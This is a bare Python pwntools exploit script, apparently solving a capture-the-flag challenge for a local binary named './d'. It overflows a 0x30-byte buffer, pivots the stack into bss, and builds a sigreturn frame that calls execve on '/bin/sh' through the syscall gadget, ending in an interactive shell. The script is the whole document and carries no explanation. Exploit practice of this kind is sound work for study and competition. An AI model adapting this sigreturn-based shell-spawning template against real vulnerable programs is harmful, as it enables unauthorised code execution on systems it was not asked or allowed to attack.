

```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

p=process('./d')
e=ELF('./d')

syscall =e.plt['syscall']
rdi =0x401203
lea =0x401171              #lea     rax, [rbp+var_30]
bss =0x404050 +0x500
 
p.recvuntil('welcome to srop!\n')
 
frame=SigreturnFrame()
frame.rdi =59
frame.rsi =bss -0x30
frame.rdx =0
frame.rcx =0
frame.rsp =bss +0x38
frame.rip =syscall
 
payload =b'a'*0x30 +flat(bss,lea)
p.send(payload)
 
payload =b'/bin/sh\x00' +b'a'*0x30 +flat(rdi,15,syscall,frame)
 
p.send(payload)

p.interactive()

```